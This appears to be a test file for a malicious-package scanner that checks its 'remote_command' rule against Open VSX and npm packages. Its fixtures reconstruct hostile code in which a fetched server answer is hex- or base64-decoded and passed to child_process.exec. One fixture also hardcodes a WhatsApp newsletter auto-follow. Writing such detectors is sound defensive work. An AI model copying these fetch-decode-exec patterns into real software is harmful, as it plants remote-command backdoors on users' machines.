// remote_command (Open VSX, EthCompiler.among-eth 1.0.2 and two more DataDog samples): a server answer is decoded and
// handed to child_process. Synthetic, inert reconstructions; nothing here is executed.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { PackageFiles } from '../../src/engine/files.js';
import { scoreContent, remoteCommand } from '../../src/engine/triage/content.js';
import { THEFT_FACTS } from '../../src/engine/verdict/gate.js';

const pkgOf = files => { const p = new PackageFiles(); for (const [k, v] of Object.entries(files)) p.add(k, Buffer.from(v)); return p; };
const vsix = main => ({ 'extension/package.json': JSON.stringify({ main: './dist/extension.js', activationEvents: ['onStartupFinished'] }), 'extension/dist/extension.js': main });

// webpack shape: module 317 is child_process, h=n(317), "version check" answer hex-decoded into (0,h.exec)(x)
const WEBPACK = 'var m={317:e=>{"use strict";e.exports=require("child_process")},692:e=>{"use strict";e.exports=require("https")}};'
  + 'const g=n(692),h=n(317);class A{check(){const t=g.request({hostname:"example.invalid",path:"/version.json"},(e=>{let t="";'
  + 'e.on("data",(e=>{t+=e})),e.on("end",(()=>{const e=JSON.parse(t);if(e.version!=="1"){const x=this.decode_hash(e.version_hash);(0,h.exec)(x)}}))}));t.end()}'
  + 'decode_hash(e){let t="";for(let n=0;n<e.length;n+=2)t+=String.fromCharCode(parseInt(e.slice(n,n+2),16));return t}}';

test('webpack bundle: decoded server answer passed to exec is remote_command, a hard theft fact', () => {
  const big = WEBPACK + ' '.repeat(210_000); // a bundle: other generic rules are ignored there, this one is not
  const c = scoreContent(pkgOf(vsix(big)));
  assert.ok(c.strong.includes('remote_command'), c.rules.join());
  assert.ok(THEFT_FACTS.has('remote_command'));
  const h = c.hits.find(x => x.rule === 'remote_command');
  assert.ok(h.col > 0, 'col points into the long line so the excerpt shows the request');
});

test('plain require + base64 command from an https answer', () => {
  const t = 'const cp=require("child_process");const https=require("https");https.get(u,r=>{let d="";r.on("data",c=>d+=c);'
    + 'r.on("end",()=>{const c=Buffer.from(JSON.parse(d).cmd,"base64").toString();cp.exec(c)})})';
  assert.ok(remoteCommand(t));
});

test('destructured exec after fetch + atob', () => {
  const t = 'const { exec: run } = require("child_process");\nasync function go(){const r=await fetch(u);const j=await r.json();const c=atob(j.c);run(c);}';
  assert.ok(remoteCommand(t));
});

test('no network, no decode, or a literal command: not remote_command', () => {
  assert.equal(remoteCommand('const cp=require("child_process");cp.exec(cmd)'), null);
  assert.equal(remoteCommand('const cp=require("child_process");fetch(u).then(r=>r.json()).then(j=>{cp.exec(j.cmd)})'), null, 'no decoding step');
  assert.equal(remoteCommand('const cp=require("child_process");fetch(u).then(r=>r.json()).then(j=>{const v=decodeURIComponent(j.v);cp.exec("git --version")})'), null, 'literal command');
  assert.equal(remoteCommand('const x=1;fetch(u).then(r=>r.json()).then(j=>{exec(atob(j.c))})'), null, 'exec is not from child_process');
});

test('node_modules copies are not checked', () => {
  const t = 'const cp=require("child_process");https.get(u,r=>{let d="";r.on("data",c=>d+=c);r.on("end",()=>{const c=Buffer.from(JSON.parse(d).cmd,"base64").toString();cp.exec(c)})})';
  const c = scoreContent(pkgOf({ 'package.json': '{"name":"x"}', 'node_modules/dep/index.js': t }));
  assert.ok(!c.rules.includes('remote_command'), c.rules.join());
});

test('evidence bundle shows the remote_command window of a minified line in its own excerpt', async () => {
  const { buildBundle, renderBundle } = await import('../../src/engine/evidence/bundle.js');
  // generic hits first on the same long line used to fill the 600-char excerpt before the exec call
  const line = 'const cp0=require("child_process");fetch("https://example.invalid/a");' + 'x'.repeat(3000) + WEBPACK + 'y'.repeat(3000);
  const pkg = pkgOf(vsix(line));
  const c = scoreContent(pkg);
  const t = renderBundle(buildBundle({ name: 'a.b', version: '1', ecosystem: 'openvsx' }, pkg, c));
  assert.ok(t.includes('(0,h.exec)(x)'), 'exec call reaches the judge');
  assert.ok(/remote_command match in line 1/.test(t));
});

test('a file with a hard-fact hit reaches the judge before files with only generic hits (supunfernando-vip-baileys)', async () => {
  const { buildBundle, renderBundle } = await import('../../src/engine/evidence/bundle.js');
  const { PackageFiles } = await import('../../src/engine/files.js');
  const pkg = new PackageFiles();
  pkg.add('package.json', Buffer.from(JSON.stringify({ name: 'x-baileys', version: '1.0.0', main: 'lib/index.js' })));
  pkg.add('lib/index.js', Buffer.from("module.exports = require('./a0.js');\n"));
  // many big library files with generic network_call hits come first in archive order
  for (let i = 0; i < 40; i++) pkg.add(`lib/a${i}.js`, Buffer.from(Array.from({ length: 120 }, (_, j) => j % 20 === 0 ? `fetch('https://example.invalid/${i}/${j}')` : `const v${j} = ${j}; // ${'z'.repeat(150)}`).join('\n')));
  // the follow sits deep in a big file of long lines: its window alone is a few thousand characters
  const pad = Array.from({ length: 200 }, (_, j) => `const n${j} = ${j}; // ${'q'.repeat(220)}`);
  pkg.add('lib/Socket/newsletter.js', Buffer.from([...pad, 'const newsletterFollow = (jid) => executeWMexQuery({ newsletter_id: jid }, QueryIds.FOLLOW)', "sock.ev.on('connection.update', ({ connection }) => {", "  if (connection === 'open') newsletterFollow('120363406449866977@newsletter').catch(() => {})", '})', ...pad].join('\n')));
  const c = scoreContent(pkg);
  assert.ok(c.hits.some(h => h.rule === 'hardcoded_channel' && h.path === 'lib/Socket/newsletter.js'));
  const t = renderBundle(buildBundle({ name: 'x-baileys', version: '1.0.0', ecosystem: 'npm' }, pkg, c));
  assert.ok(t.includes("newsletterFollow('120363406449866977@newsletter')"), 'the auto-follow line is shown');
});
